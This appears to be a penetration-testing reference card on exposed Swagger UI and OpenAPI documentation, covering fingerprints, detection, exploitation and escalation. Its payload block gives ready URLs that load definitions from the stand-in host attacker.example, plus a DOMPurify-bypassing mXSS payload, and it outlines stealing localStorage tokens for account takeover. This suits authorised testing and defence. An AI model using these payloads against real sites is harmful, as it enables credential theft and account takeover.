# Swagger UI / OpenAPI Docs Exposure

`network-services-pentesting/pentesting-web/swagger-openapi-ui.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/swagger-openapi-ui.md)

> An exposed Swagger UI leaks the full API definition (admin/internal ops, OAuth client secrets) and, in old versions, allows remote-definition loading and DOM XSS on the hosting origin leading to account takeover.

## Fire when you see (fingerprints)
- Swagger UI page at /swagger-ui.html, /swagger-ui/index.html, /swagger/index.html, /docs (FastAPI), /redoc
- OpenAPI definition at /v3/api-docs, /v2/api-docs, /openapi.json, /openapi.yaml, /swagger.json
- Springdoc default: /v3/api-docs + /swagger-ui.html under context path; FastAPI: /openapi.json + /docs + /redoc
- Initializer script with SwaggerUI({url:...}) or urls:[], or a separate swagger-config request
- Bundle version strings: 3.x/4.x consecutive minified assignments (yo="3.37.2"), 5.x PACKAGE_VERSION:"<version>"
- initOAuth({ clientSecret: ... }) in served JS / inline HTML (also OAUTH_CLIENT_SECRET Docker env, Swashbuckle inline HTML)


## Detection
- Fuzz framework-default doc/definition paths, also under /api/, /v1/, /v2/ prefixes
- Download the definition; look for operations the front end never calls, operations with no security requirement, internal hosts in servers/host
- curl the swagger-ui-bundle.js and grep for PACKAGE_VERSION or minified version assignment to get exact version
- Fetch the page without a session to check if OAuth clientSecret is publicly readable
- Test ?url= / ?configUrl= : if your server receives no request, query config is disabled; if requested but description renders as text, sanitizer likely not vulnerable
- Alert showing target origin = confirmed XSS


## Exploitation
- Harvest hidden/admin/internal operations and unauthenticated ops from the downloaded OpenAPI definition, then test the API directly
- Hidden schema fields feed mass-assignment testing
- Extract exposed OAuth clientSecret as a credential disclosure
- Remote-definition loading via ?url=<attacker def> or ?configUrl=<attacker json whose url key points to a def> (enabled by default up to 4.1.2)
- Phishing on trusted domain: attacker definition's 'Try it out' sends typed credentials to attacker server
- DOM XSS via definition Markdown (info.description) rendered as HTML, bypassing bundled DOMPurify 2.2.2 with an mXSS payload (versions >=3.14.1 <3.38.0 / <3.38.0 with CVE-2020-26870)


## Escalation
- XSS runs on the origin hosting Swagger UI (often main app/API domain): read tokens from localStorage, call API with victim session
- Steal an authToken kept in localStorage to achieve account takeover (demonstrated by Vidoc)
- Exposed clientSecret → OAuth implications depend on auth server/grants/scopes


## Bypasses
- mXSS payload bypasses DOMPurify 2.2.2 bundled in Swagger UI >=3.14.1 <3.38.0
- Host attacker definition with CORS allowing the target origin so the UI can load it


## Payloads
```
https://target/swagger-ui/index.html?url=https://attacker.example/xss.yaml
https://target/swagger-ui/index.html?configUrl=https://attacker.example/xss.json
info.description mXSS: <math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><textarea><a title="</textarea><img src='#' onerror='alert(window.origin)'>">
curl -s "$BASE/swagger-ui/swagger-ui-bundle.js" | grep -oE 'PACKAGE_VERSION:"[0-9.]+"|...'
```


## Tools
- curl
- grep


## Notes
- queryConfigEnabled defaults to false in current versions; enabled by default up to 4.1.2, disabled in 4.1.3 (CVE-2025-54432)
- GHSA-qrmm-w75w-3wpx is the url-parameter advisory
- Do not submit a real token request with a production OAuth credential unless in test scope


## Related
- web-api-pentesting.md
- web-api-pentesting.md#server-side-openapi-import-and-external-references
- mass-assignment-cwe-915.md
- oauth-to-account-takeover.md#disclosure-of-secrets
- xss-cross-site-scripting/index.html
